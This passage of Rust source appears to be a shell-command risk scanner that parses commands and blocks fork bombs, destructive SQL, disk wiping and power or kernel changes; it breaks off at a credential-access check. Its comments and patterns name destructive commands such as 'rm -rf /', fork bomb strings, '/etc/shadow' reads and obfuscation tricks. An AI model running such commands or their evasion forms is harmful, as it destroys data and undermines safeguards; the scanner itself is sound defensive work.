                    }
                }
                b'0'..=b'7' => {
                    let mut val = 0u32;
                    let mut digits = 0usize;
                    let mut j = i + 1;
                    // Skip leading 0 if followed by up to 3 octal digits (like \0162)
                    if bytes[j] == b'0' && j + 1 < bytes.len() && (b'0'..=b'7').contains(&bytes[j + 1]) {
                        j += 1;
                    }
                    while j < bytes.len() && digits < 3 && (b'0'..=b'7').contains(&bytes[j]) {
                        val = (val << 3) | u32::from(bytes[j] - b'0');
                        digits += 1;
                        j += 1;
                    }
                    if digits > 0 {
                        out.push((val & 0xFF) as u8);
                        i = j;
                    } else {
                        out.push(0);
                        i += 2;
                    }
                }
                other => {
                    out.push(other);
                    i += 2;
                }
            }
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }

    String::from_utf8_lossy(&out).into_owned()
}

fn hex_digit(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn parse_pipelines(tokens: &[Token]) -> Vec<Pipeline> {
    let mut pipelines = Vec::new();
    let mut cur_pipe = Pipeline::default();
    let mut cur_cmd = SimpleCommand::default();

    let flush_cmd = |cur_cmd: &mut SimpleCommand, cur_pipe: &mut Pipeline| {
        if !cur_cmd.words.is_empty()
            || !cur_cmd.assignments.is_empty()
            || !cur_cmd.redirections.is_empty()
            || !cur_cmd.proc_subs.is_empty()
        {
            cur_pipe.commands.push(std::mem::take(cur_cmd));
        }
    };

    let flush_pipe = |cur_pipe: &mut Pipeline, pipelines: &mut Vec<Pipeline>| {
        if !cur_pipe.commands.is_empty() {
            pipelines.push(std::mem::take(cur_pipe));
        }
    };

    let mut i = 0usize;
    while i < tokens.len() {
        match &tokens[i] {
            Token::Pipe => {
                flush_cmd(&mut cur_cmd, &mut cur_pipe);
                i += 1;
            }
            Token::AndIf | Token::OrIf | Token::Semi | Token::Amp => {
                flush_cmd(&mut cur_cmd, &mut cur_pipe);
                flush_pipe(&mut cur_pipe, &mut pipelines);
                i += 1;
            }
            Token::Redir(op) => {
                let target = if let Some(Token::Word(w)) = tokens.get(i + 1) {
                    i += 2;
                    w.clone()
                } else {
                    i += 1;
                    String::new()
                };
                cur_cmd.redirections.push(Redirection {
                    op: op.clone(),
                    target,
                });
            }
            Token::ProcSub(sub) => {
                cur_cmd.proc_subs.push(sub.clone());
                cur_cmd.words.push(format!("<({})", sub));
                i += 1;
            }
            Token::Word(w) => {
                // Leading env assignments before the command word (e.g. `FOO=1 BAR=2 rm -rf /`).
                if cur_cmd.words.is_empty() {
                    if let Some((k, v)) = split_env_assignment(w) {
                        cur_cmd.assignments.push((k.to_string(), v.to_string()));
                        i += 1;
                        continue;
                    }
                }
                cur_cmd.words.push(w.clone());
                i += 1;
            }
        }
    }

    flush_cmd(&mut cur_cmd, &mut cur_pipe);
    flush_pipe(&mut cur_pipe, &mut pipelines);
    pipelines
}

fn split_env_assignment(word: &str) -> Option<(&str, &str)> {
    let (name, val) = word.split_once('=')?;
    if name.is_empty() {
        return None;
    }
    let mut chars = name.chars();
    let first = chars.next()?;
    if !(first.is_ascii_alphabetic() || first == '_') {
        return None;
    }
    if !chars.all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return None;
    }
    Some((name, val))
}

/// Interpolates all `$VAR` / `${VAR}` substrings within words using tracked assignments
/// and performs POSIX-like whitespace word-splitting on expanded values (e.g. `A="rm -rf /"; $A`
/// or `A=r; B=m; $A$B -rf /`).
fn expand_command_words(cmd: &SimpleCommand, vars: &BTreeMap<String, String>) -> Vec<String> {
    let mut local_vars = vars.clone();
    for (k, v) in &cmd.assignments {
        local_vars.insert(k.clone(), v.clone());
    }
    let mut out = Vec::with_capacity(cmd.words.len());
    for word in &cmd.words {
        let (expanded, did_expand) = interpolate_vars_in_word(word, &local_vars);
        if did_expand && expanded.chars().any(char::is_whitespace) {
            for part in expanded.split_whitespace() {
                out.push(part.to_string());
            }
        } else {
            out.push(expanded);
        }
    }
    out
}

fn interpolate_vars_in_word(word: &str, vars: &BTreeMap<String, String>) -> (String, bool) {
    if !word.contains('$') {
        return (word.to_string(), false);
    }
    let bytes = word.as_bytes();
    let mut i = 0usize;
    let mut out = String::with_capacity(word.len());
    let mut did_expand = false;
    while i < bytes.len() {
        if bytes[i] == b'$' {
            if i + 1 < bytes.len() && bytes[i + 1] == b'{' {
                if let Some(close_rel) = word[i + 2..].find('}') {
                    let var_name = &word[i + 2..i + 2 + close_rel];
                    if !var_name.is_empty()
                        && var_name
                            .chars()
                            .all(|c| c.is_ascii_alphanumeric() || c == '_')
                    {
                        if let Some(val) = vars.get(var_name) {
                            out.push_str(val);
                            did_expand = true;
                            i = i + 2 + close_rel + 1;
                            continue;
                        }
                    }
                }
            } else if i + 1 < bytes.len()
                && (bytes[i + 1].is_ascii_alphabetic() || bytes[i + 1] == b'_')
            {
                let start = i + 1;
                let mut end = start;
                while end < bytes.len()
                    && (bytes[end].is_ascii_alphanumeric() || bytes[end] == b'_')
                {
                    end += 1;
                }
                let var_name = &word[start..end];
                if let Some(val) = vars.get(var_name) {
                    out.push_str(val);
                    did_expand = true;
                    i = end;
                    continue;
                }
            }
        }
        if let Some(ch) = word[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    (out, did_expand)
}

#[derive(Debug, Clone)]
struct UnwrappedCommand {
    exec_basename: Option<String>,
    args: Vec<String>,
    via_sudo: bool,
    via_xargs: bool,
}

impl UnwrappedCommand {
    fn display_short(&self) -> String {
        let mut s = self.exec_basename.clone().unwrap_or_default();
        if !self.args.is_empty() {
            s.push(' ');
            s.push_str(&self.args.join(" "));
        }
        truncate_segment(&s)
    }
}

/// Iteratively unwraps transparent execution wrappers (`sudo`, `doas`, `env`, `env -S`, `command`,
/// `builtin`, `exec`, `nohup`, `time`, `timeout`, `nice`, `ionice`, `stdbuf`, `busybox`, `xargs`).
fn unwrap_command(words: &[String]) -> UnwrappedCommand {
    let mut owned_words: Vec<String> = words.to_vec();
    let mut idx = 0usize;
    let mut via_sudo = false;
    let mut via_xargs = false;
    let max_iters = owned_words.len().saturating_add(16).min(1024);

    for _ in 0..max_iters {
        // Skip inline env assignments that appear after wrappers like `env FOO=1 rm`
        while idx < owned_words.len() && split_env_assignment(&owned_words[idx]).is_some() {
            idx += 1;
        }
        if idx >= owned_words.len() {
            return UnwrappedCommand {
                exec_basename: None,
                args: Vec::new(),
                via_sudo,
                via_xargs,
            };
        }

        let base = command_basename(&owned_words[idx]);
        match base.as_str() {
            // POSIX shell reserved keywords that prefix another command (`! rm -rf /`, `if rm -rf /; ...`)
            "!" | "if" | "then" | "else" | "elif" | "while" | "until" | "do" | "coproc" | "{"
            | "}" => {
                idx += 1;
            }
            "sudo" | "doas" => {
                via_sudo = true;
                idx += 1;
                while idx < owned_words.len() {
                    let a = owned_words[idx].as_str();
                    if a == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(
                        a,
                        "-u" | "-g"
                            | "-C"
                            | "-D"
                            | "-h"
                            | "-p"
                            | "-r"
                            | "-t"
                            | "-T"
                            | "-U"
                            | "--user"
                            | "--group"
                            | "--chdir"
                            | "--host"
                            | "--prompt"
                            | "--role"
                            | "--type"
                            | "--close-from"
                            | "--other-user"
                            | "--command-timeout"
                    ) {
                        idx += 2;
                    } else if a.starts_with('-') || split_env_assignment(a).is_some() {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "env" => {
                let start_idx = idx;
                let mut scan = idx + 1;
                let mut split_s_payload: Option<(Vec<String>, usize)> = None;
                while scan < owned_words.len() {
                    let a = owned_words[scan].as_str();
                    if a == "--" {
                        scan += 1;
                        break;
                    }
                    if a == "-S" || a == "--split-string" {
                        if let Some(payload) = owned_words.get(scan + 1) {
                            let parts: Vec<String> = payload
                                .split_whitespace()
                                .map(|s| s.to_string())
                                .collect();
                            split_s_payload = Some((parts, scan + 2));
                            break;
                        }
                        scan += 1;
                    } else if let Some(rest) = a.strip_prefix("-S").filter(|r| !r.is_empty()) {
                        let parts: Vec<String> = rest
                            .split_whitespace()
                            .map(|s| s.to_string())
                            .collect();
                        split_s_payload = Some((parts, scan + 1));
                        break;
                    } else if let Some(rest) = a.strip_prefix("--split-string=") {
                        let parts: Vec<String> = rest
                            .split_whitespace()
                            .map(|s| s.to_string())
                            .collect();
                        split_s_payload = Some((parts, scan + 1));
                        break;
                    } else if matches!(a, "-u" | "-C" | "--unset" | "--chdir") {
                        scan += 2;
                    } else if a.starts_with('-') || split_env_assignment(a).is_some() {
                        scan += 1;
                    } else {
                        break;
                    }
                }
                if let Some((mut parts, tail_idx)) = split_s_payload {
                    if tail_idx < owned_words.len() {
                        parts.extend_from_slice(&owned_words[tail_idx..]);
                    }
                    owned_words = parts;
                    idx = 0;
                    continue;
                }
                if scan >= owned_words.len() {
                    // Bare `env` (prints all environment variables) — do not erase it!
                    return UnwrappedCommand {
                        exec_basename: Some("env".to_string()),
                        args: owned_words[start_idx + 1..].to_vec(),
                        via_sudo,
                        via_xargs,
                    };
                }
                idx = scan;
            }
            "command" | "builtin" | "exec" | "nohup" | "time" | "setsid" | "busybox" | "strace"
            | "ltrace" => {
                idx += 1;
                while idx < owned_words.len() {
                    let a = owned_words[idx].as_str();
                    if a == "--" {
                        idx += 1;
                        break;
                    }
                    if base == "command" && (a == "-v" || a == "-V") {
                        // `command -v foo` is a read-only check, do not unwrap as executing `foo`!
                        return UnwrappedCommand {
                            exec_basename: Some("which".to_string()),
                            args: owned_words[idx + 1..].to_vec(),
                            via_sudo,
                            via_xargs,
                        };
                    }
                    if a.starts_with('-') {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            "timeout" | "watch" => {
                idx += 1;
                while idx < owned_words.len() && owned_words[idx].starts_with('-') {
                    if matches!(
                        owned_words[idx].as_str(),
                        "-k" | "-s" | "-n" | "--kill-after" | "--signal" | "--interval"
                    ) {
                        idx += 2;
                    } else {
                        idx += 1;
                    }
                }
                // Skip duration argument for `timeout <dur> <cmd>`
                if base == "timeout" && idx < owned_words.len() {
                    idx += 1;
                }
            }
            "nice" | "ionice" | "stdbuf" | "chrt" => {
                idx += 1;
                while idx < owned_words.len() && owned_words[idx].starts_with('-') {
                    if matches!(
                        owned_words[idx].as_str(),
                        "-n" | "-c" | "-i" | "-o" | "-e" | "-p" | "--adjustment"
                    ) {
                        idx += 2;
                    } else {
                        idx += 1;
                    }
                }
            }
            "xargs" => {
                via_xargs = true;
                idx += 1;
                while idx < owned_words.len() {
                    let a = owned_words[idx].as_str();
                    if a == "--" {
                        idx += 1;
                        break;
                    }
                    if matches!(
                        a,
                        "-I" | "-L"
                            | "-n"
                            | "-P"
                            | "-d"
                            | "-E"
                            | "-a"
                            | "-s"
                            | "--replace"
                            | "--max-args"
                            | "--max-procs"
                            | "--delimiter"
                            | "--eof"
                            | "--arg-file"
                            | "--max-chars"
                            | "--max-lines"
                    ) {
                        idx += 2;
                    } else if a.starts_with('-') {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
            _ => {
                return UnwrappedCommand {
                    exec_basename: Some(base),
                    args: owned_words[idx + 1..].to_vec(),
                    via_sudo,
                    via_xargs,
                };
            }
        }
    }

    UnwrappedCommand {
        exec_basename: owned_words.get(idx).map(|w| command_basename(w)),
        args: if idx < owned_words.len() {
            owned_words[idx + 1..].to_vec()
        } else {
            Vec::new()
        },
        via_sudo,
        via_xargs,
    }
}

fn command_basename(word: &str) -> String {
    let trimmed = word.trim_matches(|c| c == '\'' || c == '"');
    let after_slash = trimmed
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(trimmed);
    let lower = after_slash.to_ascii_lowercase();
    lower
        .strip_suffix(".exe")
        .or_else(|| lower.strip_suffix(".cmd"))
        .or_else(|| lower.strip_suffix(".bat"))
        .unwrap_or(&lower)
        .to_string()
}

// ============================================================================
// Specialized Security Detectors
// ============================================================================

fn check_fork_bomb_body(fn_name: &str, body: &str, script: &str) -> Option<ShellFinding> {
    if fn_name.is_empty() {
        return None;
    }
    let double_pipe = format!("{}|{}", fn_name, fn_name);
    let double_bg_1 = format!("{}&{}", fn_name, fn_name);
    let double_bg_2 = format!("{};{}", fn_name, fn_name);
    let calls = body.matches(fn_name).count();
    let is_recursive_fork = (body.contains(&double_pipe) && body.contains('&'))
        || (body.contains(&double_bg_1) && body.contains('&'))
        || (calls >= 2 && body.contains('&') && (body.contains(&double_bg_2) || body.contains('|')));
    if is_recursive_fork {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-FORK-BOMB".to_string(),
            reason: format!(
                "POSIX fork bomb function '{}' detected and hard-blocked",
                fn_name
            ),
            hints: vec!["Fork bombs cause immediate system denial-of-service.".into()],
            matched_segment: truncate_segment(script),
        });
    }
    None
}

/// Detects POSIX and cross-platform fork bombs (`:(){ :|:& };:`, multiple functions,
/// `:(){ :& :& };:`, `function b { b|b& }; b`, arbitrary function names, `%0|%0`).
fn detect_fork_bomb(script: &str) -> Option<ShellFinding> {
    let compact: String = script.chars().filter(|c| !c.is_whitespace()).collect();
    let lower = compact.to_ascii_lowercase();

    // Windows batch fork bomb `%0|%0`
    if lower.contains("%0|%0") {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-FORK-BOMB".to_string(),
            reason: "Windows batch fork bomb (`%0|%0`) detected and hard-blocked".to_string(),
            hints: vec!["Fork bombs exhaust OS process tables and crash the host.".into()],
            matched_segment: truncate_segment(script),
        });
    }

    // 1. Scan ALL `<fn>(){...}` definitions in the script (not just the first!)
    let mut search_from = 0usize;
    while let Some(rel) = compact[search_from..].find("(){") {
        let paren_pos = search_from + rel;
        let before = &compact[..paren_pos];
        let fn_name = before
            .rsplit([';', '\n', '&', '|', '}'])
            .next()
            .unwrap_or("");
        let fn_name = fn_name.strip_prefix("function").unwrap_or(fn_name);
        let body_start = paren_pos + 3;
        if let Some(close_rel) = compact[body_start..].find('}') {
            let body = &compact[body_start..body_start + close_rel];
            if let Some(f) = check_fork_bomb_body(fn_name, body, script) {
                return Some(f);
            }
            search_from = body_start + close_rel + 1;
        } else {
            break;
        }
    }

    // 2. Scan `function <name> { ... }` (bash/zsh syntax without `()`)
    let mut fn_from = 0usize;
    while let Some(rel) = compact[fn_from..].find("function") {
        let kw_pos = fn_from + rel;
        let after_kw = &compact[kw_pos + 8..];
        if let Some(brace_rel) = after_kw.find('{') {
            let raw_name = &after_kw[..brace_rel];
            let fn_name = raw_name.strip_suffix("()").unwrap_or(raw_name);
            let valid_name = !fn_name.is_empty()
                && !fn_name.contains([';', '|', '&', '}']);
            let body_start = kw_pos + 8 + brace_rel + 1;
            if valid_name {
                if let Some(close_rel) = compact[body_start..].find('}') {
                    let body = &compact[body_start..body_start + close_rel];
                    if let Some(f) = check_fork_bomb_body(fn_name, body, script) {
                        return Some(f);
                    }
                    fn_from = body_start + close_rel + 1;
                    continue;
                }
            }
        }
        fn_from = kw_pos + 8;
    }

    // Also detect `while true; do ... & done` infinite background process spawning
    if (lower.contains("whiletrue") || lower.contains("while:") || lower.contains("while1"))
        && lower.contains("fork")
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-FORK-BOMB".to_string(),
            reason: "infinite fork loop detected and hard-blocked".to_string(),
            hints: vec!["Unbounded fork loops exhaust system resources.".into()],
            matched_segment: truncate_segment(script),
        });
    }

    None
}

/// Detects destructive SQL statements when passed directly as raw SQL text.
fn detect_raw_sql_statement(script: &str) -> Option<ShellFinding> {
    let trimmed = script.trim_start();
    let first_word = trimmed
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
        .next()
        .unwrap_or("")
        .to_ascii_uppercase();
    if matches!(first_word.as_str(), "DROP" | "TRUNCATE" | "DELETE") {
        return detect_destructive_sql(trimmed);
    }
    None
}

/// Inspects a SQL text snippet for `DROP DATABASE`, `DROP TABLE`, `TRUNCATE`, or `DELETE FROM` without `WHERE`.
fn detect_destructive_sql(sql: &str) -> Option<ShellFinding> {
    // Split on `;` so multi-statement SQL like `SELECT 1; DROP TABLE users;` is caught accurately.
    for stmt in sql.split(';') {
        let words: Vec<String> = stmt
            .split(|c: char| c.is_whitespace() || matches!(c, '(' | ')' | ','))
            .filter(|w| !w.is_empty())
            .map(|w| w.to_ascii_uppercase())
            .collect();
        if words.is_empty() {
            continue;
        }

        // DROP DATABASE / DROP SCHEMA / DROP TABLE
        if words[0] == "DROP" {
            let obj = words.get(1).map(String::as_str).unwrap_or("");
            if matches!(obj, "DATABASE" | "SCHEMA" | "TABLE" | "INDEX" | "USER" | "ROLE") {
                return Some(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: true,
                    rule_id: "SHELL-SQL-DROP".to_string(),
                    reason: format!(
                        "destructive SQL statement `DROP {}` detected: '{}'",
                        obj,
                        truncate_segment(stmt.trim())
                    ),
                    hints: vec![
                        "Back up the database/table first and test migrations in a staging environment.".into(),
                    ],
                    matched_segment: truncate_segment(stmt.trim()),
                });
            }
        }

        // TRUNCATE [TABLE] ...
        if words[0] == "TRUNCATE" {
            return Some(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: true,
                rule_id: "SHELL-SQL-TRUNCATE".to_string(),
                reason: format!(
                    "destructive SQL `TRUNCATE` wipes all table rows: '{}'",
                    truncate_segment(stmt.trim())
                ),
                hints: vec!["Back up data or use a scoped `DELETE ... WHERE ...` inside a transaction.".into()],
                matched_segment: truncate_segment(stmt.trim()),
            });
        }

        // DELETE FROM <table> without WHERE
        if words[0] == "DELETE" && words.iter().any(|w| w == "FROM") {
            let has_where = words.iter().any(|w| w == "WHERE");
            if !has_where {
                return Some(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: true,
                    rule_id: "SHELL-SQL-DELETE-NO-WHERE".to_string(),
                    reason: format!(
                        "unscoped SQL `DELETE FROM` without `WHERE` clause wipes entire table: '{}'",
                        truncate_segment(stmt.trim())
                    ),
                    hints: vec![
                        "Add a strict `WHERE` clause and preview affected rows with `SELECT COUNT(*) ... WHERE ...` first.".into(),
                    ],
                    matched_segment: truncate_segment(stmt.trim()),
                });
            }
        }
    }
    None
}

fn is_powershell_encoded_flag(arg: &str) -> bool {
    let low = arg.to_ascii_lowercase();
    let stripped = low
        .strip_prefix('-')
        .or_else(|| low.strip_prefix('/'))
        .unwrap_or("");
    matches!(stripped, "e" | "ec")
        || (!stripped.is_empty()
            && stripped.len() >= 2
            && "encodedcommand".starts_with(stripped))
}

fn is_powershell_command_flag(arg: &str) -> bool {
    let low = arg.to_ascii_lowercase();
    let stripped = low
        .strip_prefix('-')
        .or_else(|| low.strip_prefix('/'))
        .unwrap_or("");
    !stripped.is_empty() && "command".starts_with(stripped)
}

fn extract_embedded_shell_scripts(exec_name: &str, args: &[String]) -> Option<Vec<String>> {
    let mut out = Vec::new();
    match exec_name {
        "eval" => {
            if !args.is_empty() {
                out.push(args.join(" "));
            }
        }
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash" | "fish" | "su" => {
            let mut i = 0usize;
            while i < args.len() {
                let a = args[i].as_str();
                if a == "-c" {
                    if let Some(script) = args.get(i + 1) {
                        out.push(script.clone());
                    }
                    i += 2;
                } else if let Some(rest) = a.strip_prefix("-c").filter(|r| !r.is_empty()) {
                    // Attached form: `bash -c'rm -rf /'` or `sh -c"..."`
                    out.push(rest.to_string());
                    i += 1;
                } else if a.starts_with('-') && !a.starts_with("--") && a.contains('c') {
                    // Combined short flags like `bash -lc "rm -rf /"` or `bash -lc'rm -rf /'`
                    if let Some(c_pos) = a.find('c') {
                        let tail = &a[c_pos + 1..];
                        if !tail.is_empty() && !tail.chars().all(|ch| ch.is_ascii_alphabetic()) {
                            out.push(tail.to_string());
                            i += 1;
                            continue;
                        }
                    }
                    if let Some(script) = args.get(i + 1) {
                        out.push(script.clone());
                    }
                    i += 2;
                } else {
                    i += 1;
                }
            }
        }
        "cmd" => {
            let mut i = 0usize;
            while i < args.len() {
                if args[i].eq_ignore_ascii_case("/c") || args[i].eq_ignore_ascii_case("/k") {
                    if i + 1 < args.len() {
                        out.push(args[i + 1..].join(" "));
                    }
                    break;
                }
                i += 1;
            }
        }
        "powershell" | "pwsh" => {
            let mut i = 0usize;
            while i < args.len() {
                if is_powershell_command_flag(&args[i]) {
                    if i + 1 < args.len() {
                        out.push(args[i + 1..].join(" "));
                    }
                    break;
                } else if is_powershell_encoded_flag(&args[i]) {
                    if let Some(b64) = args.get(i + 1) {
                        if let Ok(decoded_bytes) = base64_decode(b64) {
                            if decoded_bytes.len() >= 2 && decoded_bytes.len().is_multiple_of(2) {
                                // PowerShell EncodedCommand is UTF-16LE.
                                let utf16: Vec<u16> = decoded_bytes
                                    .as_chunks::<2>()
                                    .0
                                    .iter()
                                    .map(|c| u16::from_le_bytes([c[0], c[1]]))
                                    .collect();
                                let decoded = String::from_utf16_lossy(&utf16);
                                if !decoded.trim().is_empty() {
                                    out.push(decoded);
                                }
                            }
                        }
                    }
                    break;
                }
                i += 1;
            }
        }
        _ => return None,
    }
    if out.is_empty() {
        None
    } else {
        Some(out)
    }
}

fn analyze_inline_interpreter(
    exec_name: &str,
    args: &[String],
    full_seg: &str,
) -> Option<ShellFinding> {
    let flags: &[&str] = match exec_name {
        "python" | "python3" | "python2" => &["-c"],
        "perl" => &["-e", "-E"],
        "ruby" => &["-e"],
        "node" | "nodejs" => &["-e", "--eval", "-p", "--print"],
        "php" => &["-r"],
        _ => return None,
    };

    let code = args.iter().enumerate().find_map(|(i, a)| {
        for &flag in flags {
            if a == flag {
                return args.get(i + 1).map(|s| s.as_str());
            }
            if let Some(rest) = a.strip_prefix(&format!("{flag}=")).filter(|r| !r.is_empty()) {
                return Some(rest);
            }
            if flag.len() == 2 {
                if let Some(rest) = a.strip_prefix(flag).filter(|r| !r.is_empty()) {
                    return Some(rest);
                }
            }
        }
        None
    });

    if let Some(snippet) = code {
        return analyze_inline_interpreter_code(exec_name, snippet, full_seg);
    }

    // Check `python -m <module>` for risky stdlib/remote modules.
    if matches!(exec_name, "python" | "python3" | "python2") {
        if let Some(pos) = args.iter().position(|a| a == "-m") {
            if let Some(module) = args.get(pos + 1) {
                let low = module.to_ascii_lowercase();
                if matches!(low.as_str(), "http.server" | "pty" | "smtpd" | "ftpd" | "venv" | "pip")
                {
                    return Some(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-PYTHON-MODULE".to_string(),
                        reason: format!(
                            "invoking sensitive python module `-m {}` requires explicit confirmation",
                            module
                        ),
                        hints: vec!["Confirm before starting servers or invoking module runners.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
        }
    }

    None
}

fn analyze_inline_interpreter_code(
    exec_name: &str,
    code: &str,
    full_seg: &str,
) -> Option<ShellFinding> {
    let low = code.to_ascii_lowercase();

    if low.contains("os.fork") || low.contains("fork while fork") || low.contains("while 1: os.fork") {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-FORK-BOMB".to_string(),
            reason: format!("inline {} fork bomb detected", exec_name),
            hints: vec!["Fork bombs are strictly prohibited.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    if low.contains("rmtree")
        || low.contains("rm -rf")
        || low.contains("/etc/shadow")
        || low.contains("subprocess") && low.contains("rm")
        || low.contains("os.system") && (low.contains("rm") || low.contains("dd ") || low.contains("mkfs"))
        || low.contains("fs.rmsync") && low.contains("recursive")
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-INLINE-DESTRUCTIVE".to_string(),
            reason: format!(
                "destructive inline {} script detected: '{}'",
                exec_name,
                truncate_segment(code)
            ),
            hints: vec!["Avoid destructive one-liner scripts; use explicit audited operations.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    None
}

fn analyze_disk_destruction(
    exec_name: &str,
    args: &[String],
    full_seg: &str,
) -> Option<ShellFinding> {
    if exec_name.starts_with("mkfs")
        || matches!(
            exec_name,
            "mke2fs"
                | "mkswap"
                | "fdisk"
                | "sfdisk"
                | "cfdisk"
                | "parted"
                | "gparted"
                | "gdisk"
                | "sgdisk"
                | "wipefs"
                | "shred"
                | "blkdiscard"
                | "diskpart"
                | "lvremove"
                | "vgremove"
                | "pvremove"
        )
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-DISK-DESTROY".to_string(),
            reason: format!("disk/partition destruction command '{}' hard-blocked", exec_name),
            hints: vec![
                "Disk formatting, wiping, and partitioning tools are permanently blocked from automated execution.".into(),
            ],
            matched_segment: full_seg.to_string(),
        });
    }

    if exec_name == "dd" {
        let writes_dev = args.iter().any(|a| {
            a.strip_prefix("of=")
                .is_some_and(is_block_device_path)
        });
        if writes_dev {
            return Some(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-DD-DEVICE".to_string(),
                reason: format!("raw block-device overwrite via `dd` hard-blocked: '{}'", full_seg),
                hints: vec!["Never run `dd` writing to `/dev/sd*`, `/dev/nvme*`, or raw disks.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
        return Some(ShellFinding {
            level: RiskLevel::High,
            confirmable: true,
            rule_id: "SHELL-DD-WRITE".to_string(),
            reason: format!("low-level `dd` copy requires explicit confirmation: '{}'", full_seg),
            hints: vec!["Verify `if=` and `of=` targets carefully before executing `dd`.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    if exec_name == "format" {
        let looks_drive_format = args.iter().any(|a| {
            let low = a.to_ascii_lowercase();
            (low.len() == 2 && low.ends_with(':') && low.as_bytes()[0].is_ascii_alphabetic())
                || low.starts_with("/fs:")
                || low == "/q"
                || low == "/y"
        });
        if looks_drive_format {
            return Some(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-DISK-FORMAT".to_string(),
                reason: format!("drive formatting command hard-blocked: '{}'", full_seg),
                hints: vec!["Disk formatting is permanently prohibited.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
    }

    if exec_name == "zpool" && args.first().is_some_and(|s| s == "destroy") {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-DISK-DESTROY".to_string(),
            reason: format!("ZFS storage pool destruction hard-blocked: '{}'", full_seg),
            hints: vec!["Pool destruction is irreversible and blocked.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    None
}

fn analyze_power_or_kernel(
    exec_name: &str,
    args: &[String],
    full_seg: &str,
) -> Option<ShellFinding> {
    if matches!(
        exec_name,
        "shutdown" | "reboot" | "poweroff" | "halt" | "kexec" | "insmod" | "rmmod"
    ) {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-POWER-KERNEL".to_string(),
            reason: format!("system power/boot/kernel command '{}' hard-blocked", exec_name),
            hints: vec!["Power control and kernel module manipulation cannot be automated.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    if matches!(exec_name, "init" | "telinit")
        && args.first().is_some_and(|a| matches!(a.as_str(), "0" | "6"))
    {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-POWER-INIT".to_string(),
            reason: format!("runlevel shutdown/reboot (`{} {}`) hard-blocked", exec_name, args[0]),
            hints: vec!["Host power state changes are blocked.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    if exec_name == "systemctl" {
        let sub = args.first().map(String::as_str).unwrap_or("");
        if matches!(sub, "poweroff" | "reboot" | "halt" | "kexec" | "hibernate" | "suspend") {
            return Some(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-SYSTEMCTL-POWER".to_string(),
                reason: format!("`systemctl {}` host power disruption hard-blocked", sub),
                hints: vec!["Host shutdown/reboot via systemctl is prohibited.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
        if matches!(sub, "stop" | "disable" | "mask" | "restart") {
            return Some(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-SYSTEMCTL-SERVICE".to_string(),
                reason: format!("service state mutation `systemctl {}` requires confirmation", sub),
                hints: vec!["Verify service dependencies before stopping or disabling daemons.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
        if matches!(sub, "status" | "list-units" | "is-active") {
            return Some(ShellFinding {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-SAFE-READONLY".to_string(),
                reason: format!("read-only `systemctl {}` inspection", sub),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            });
        }
    }

    if exec_name == "modprobe" && args.iter().any(|a| a == "-r" || a == "--remove") {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-KERNEL-MODULE".to_string(),
            reason: "removing kernel modules via `modprobe -r` is hard-blocked".to_string(),
            hints: vec!["Kernel module removal is prohibited.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    if exec_name == "sysctl" && args.iter().any(|a| a == "-w" || a == "--write" || a.contains('=')) {
        return Some(ShellFinding {
            level: RiskLevel::CriticalBlocked,
            confirmable: false,
            rule_id: "SHELL-KERNEL-SYSCTL".to_string(),
            reason: "modifying kernel runtime parameters via `sysctl -w` is blocked".to_string(),
            hints: vec!["Use `sysctl <key>` without `-w` to inspect parameters safely.".into()],
            matched_segment: full_seg.to_string(),
        });
    }

    None
}

fn analyze_credential_access(
    exec_name: &str,
